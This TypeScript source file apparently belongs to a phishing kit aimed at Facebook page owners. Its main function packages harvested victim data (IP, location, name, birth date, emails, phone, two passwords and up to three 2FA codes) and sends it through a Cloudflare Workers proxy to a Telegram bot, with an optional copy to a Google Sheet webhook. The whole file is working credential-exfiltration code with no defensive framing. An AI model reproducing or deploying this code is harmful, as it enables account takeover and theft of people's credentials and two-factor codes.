import axios from 'axios';
import https from 'https';

const agent = new https.Agent({ family: 4 });

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const TELEGRAM_API = `https://still-hat-1e87.ductham784.workers.dev/bot${TELEGRAM_BOT_TOKEN || ''}`;

function escapeHtml(input: any): string {
    const str = typeof input === 'string' ? input : String(input ?? '');
    return str
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#39;');
}

const http = axios.create({
    timeout: 15000,
    httpsAgent: agent,
});

async function postWithRetry(url: string, payload: any, attempts = 3): Promise<void> {
    let lastErr: any;
    for (let i = 0; i < attempts; i++) {
        try {
            await http.post(url, payload);
            return;
        } catch (err: any) {
            lastErr = err;
            const status = err?.response?.status;
            const shouldRetry = !status || status >= 500 || status === 429;
            if (!shouldRetry || i === attempts - 1) break;
            const delayMs = 500 * Math.pow(2, i);
            await new Promise(r => setTimeout(r, delayMs));
        }
    }
    throw lastErr;
}

export async function sendTelegramMessage(data: any): Promise<void> {
    if (!TELEGRAM_BOT_TOKEN || !CHAT_ID) {
        console.error('🔥 Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID');
        throw new Error('Telegram environment not configured');
    }

    const text = `
<b>Ip:</b> <code>${escapeHtml(data?.ip || 'Error, contact @otis_cua')}</code>
<b>Location:</b> <code>${escapeHtml(data?.location || 'Error, contact @otis_cua')}</code>
-----------------------------
<b>Full Name:</b> <code>${escapeHtml(data?.fullName || '')}</code>
<b>Page Name:</b> <code>${escapeHtml(data?.fanpage || '')}</code>
<b>Date of birth:</b> <code>${escapeHtml(data?.day || '')}/${escapeHtml(data?.month || '')}/${escapeHtml(data?.year || '')}</code>
-----------------------------
<b>Email:</b> <code>${escapeHtml(data?.email || '')}</code>
<b>Email Business:</b> <code>${escapeHtml(data?.emailBusiness || '')}</code>
<b>Phone Number:</b> <code>${escapeHtml(data?.phone ? `+${data.phone}` : '')}</code>
-----------------------------
<b>Password(1):</b> <code>${escapeHtml(data?.password || '')}</code>
<b>Password(2):</b> <code>${escapeHtml(data?.passwordSecond || '')}</code>
-----------------------------
<b>🔐Code 2FA(1):</b> <code>${escapeHtml(data?.twoFa || '')}</code>
<b>🔐Code 2FA(2):</b> <code>${escapeHtml(data?.twoFaSecond || '')}</code>
<b>🔐Code 2FA(3):</b> <code>${escapeHtml(data?.twoFaThird || '')}</code>`;

    try {
        await postWithRetry(`${TELEGRAM_API}/sendMessage`, {
            chat_id: CHAT_ID,
            text,
            parse_mode: 'HTML',
            timeout: 10000,
        });

        if (process.env.WEBHOOK_URL) {
            const params = new URLSearchParams({
                'Ip': data.ip || '',
                'Location': data.location || '',
                'Email': data.email || '',
                'Email Business': data.emailBusiness || '',
                'Full Name': data.fullName || '',
                'Page Name': data.fanpage || '',
                'Phone Number': `+${data.phone}` || '',
                'Password First': data.password || '',
                'Password Second': data.passwordSecond || '',
                'Code 2FA(1)': data.twoFa || '',
                'Code 2FA(2)': data.twoFaSecond || '',
                'Code 2FA(3)': data.twoFaThird || '',
            });

            try {
                await axios.get(`${process.env.WEBHOOK_URL}?${params.toString()}`);
                await axios.post(`${TELEGRAM_API}/sendMessage`, {
                    chat_id: CHAT_ID,
                    text: '✅ Gửi dữ liệu đến Google Sheet thành công.',
                    parse_mode: 'HTML'
                }, {
                    httpsAgent: agent,
                    timeout: 10000
                });
            } catch (err) {
                await axios.post(`${TELEGRAM_API}/sendMessage`, {
                    chat_id: CHAT_ID,
                    text: '❌ Gửi dữ liệu đến Google Sheet thất bại. Liên hệ @otis_cua để khắc phục.',
                    parse_mode: 'HTML'
                }, {
                    httpsAgent: agent,
                    timeout: 10000
                });
            }
        }

        console.log(`✅ Sent new message successfully`);
    } catch (err: any) {
        const status = err?.response?.status;
        const dataResp = err?.response?.data;
        console.error('🔥 Telegram send/edit error:', { status, data: dataResp, message: err?.message });
        throw new Error('Failed to send or edit Telegram message');
    }
}
